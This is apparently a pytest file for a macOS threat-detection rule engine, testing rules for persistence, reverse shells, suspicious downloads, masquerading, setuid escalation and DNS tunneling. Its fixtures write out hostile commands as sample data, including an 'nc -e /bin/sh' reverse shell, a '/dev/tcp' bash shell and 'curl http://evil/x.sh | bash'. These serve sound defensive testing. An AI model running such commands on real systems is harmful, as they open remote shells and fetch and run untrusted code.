from detection.models import Severity, ThreatCategory
from detection.rule_engine import Rule, RuleEngine
from detection.rules import ALL_RULES

from .factories import file_event, network_event, process_event, wireshark_event, zeek_dns_event


def _fire(event) -> set[str]:
    engine = RuleEngine(ALL_RULES)
    return {d.rule_id for d in engine.evaluate(event)}


def test_all_rules_have_unique_ids():
    ids = [r.rule_id for r in ALL_RULES]
    assert len(ids) == len(set(ids))


# --- persistence -----------------------------------------------------------
def test_persist_file_write_to_launch_agents():
    event = file_event("/Users/x/Library/LaunchAgents/evil.plist")
    assert "PERSIST-001" in _fire(event)


def test_persist_file_write_elsewhere_does_not_fire():
    event = file_event("/Users/x/Documents/notes.txt")
    assert "PERSIST-001" not in _fire(event)


def test_persist_process_exec_from_launch_daemons():
    event = process_event("evil", "/Library/LaunchDaemons/evil", [])
    assert "PERSIST-002" in _fire(event)


# --- suspicious download ----------------------------------------------------
def test_suspicious_download_risky_extension():
    event = process_event("curl", "/usr/bin/curl", ["curl", "-o", "/tmp/payload.sh", "http://x/y"])
    assert "DOWNLOAD-001" in _fire(event)


def test_normal_curl_usage_does_not_fire():
    event = process_event("curl", "/usr/bin/curl", ["curl", "https://api.example.com/data.json"])
    assert "DOWNLOAD-001" not in _fire(event)


# --- reverse shell -----------------------------------------------------------
def test_reverse_shell_nc_binary():
    event = process_event("nc", "/usr/bin/nc", ["nc", "-e", "/bin/sh", "1.2.3.4", "4444"])
    assert "REVSHELL-001" in _fire(event)


def test_reverse_shell_dev_tcp():
    event = process_event("bash", "/bin/bash", ["bash", "-c", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"])
    assert "REVSHELL-002" in _fire(event)


def test_reverse_shell_pipe_to_shell():
    event = process_event("bash", "/bin/bash", ["curl", "http://evil/x.sh", "|", "bash"])
    assert "REVSHELL-003" in _fire(event)


def test_reverse_shell_known_port():
    event = network_event(200, "10.0.0.5:50000", "1.2.3.4:4444")
    assert "REVSHELL-004" in _fire(event)


def test_benign_process_no_reverse_shell():
    event = process_event("Safari", "/Applications/Safari.app/Contents/MacOS/Safari", ["Safari"])
    fired = _fire(event)
    assert not any(r.startswith("REVSHELL") for r in fired)


# --- malware behaviour -------------------------------------------------------
def test_masquerading_process():
    event = process_event("com.apple.fakeupdate", "/tmp/.hidden/com.apple.fakeupdate", [])
    fired = _fire(event)
    assert "MALWARE-001" in fired


def test_legit_system_process_not_flagged():
    event = process_event("com.apple.WindowServer", "/System/Library/PrivateFrameworks/WindowServer", [])
    assert "MALWARE-001" not in _fire(event)


def test_hidden_directory_execution():
    event = process_event("payload", "/Users/x/.config/.cache/payload", [])
    assert "MALWARE-002" in _fire(event)


# --- privilege escalation ----------------------------------------------------
def test_privilege_escalation_setuid():
    event = process_event("chmod", "/bin/chmod", ["chmod", "+s", "/tmp/backdoor"])
    assert "PRIVESC-001" in _fire(event)


def test_routine_sudo_not_flagged():
    event = process_event("sudo", "/usr/bin/sudo", ["sudo", "ls", "/etc"])
    assert "PRIVESC-001" not in _fire(event)


# --- dns tunneling (shape) ----------------------------------------------------
def test_dns_tunneling_long_high_entropy_query():
    event = zeek_dns_event("kq83jf92mvle0za.evil-c2.net")
    assert "DNSTUNNEL-001" in _fire(event)


def test_normal_dns_query_not_flagged():
    event = zeek_dns_event("www.apple.com")
    assert "DNSTUNNEL-001" not in _fire(event)


# --- cross-cutting: a rule that raises must not block the others ------------
def test_rule_exception_does_not_prevent_other_rules_from_firing():
    def _boom(event, structured):
        raise RuntimeError("simulated bug in one rule")

    broken_rule = Rule(
        rule_id="BROKEN-001",
        title="Deliberately broken rule for testing",
        category=ThreatCategory.MALWARE_BEHAVIOR,
        base_severity=Severity.LOW,
        matcher=_boom,
        describe=lambda e, s: "unreachable",
    )

    event = process_event("nc", "/usr/bin/nc", ["nc", "-e", "/bin/sh", "1.2.3.4", "4444"])
    engine = RuleEngine([broken_rule, *ALL_RULES])
    fired = {d.rule_id for d in engine.evaluate(event)}
    assert "REVSHELL-001" in fired
    assert "BROKEN-001" not in fired
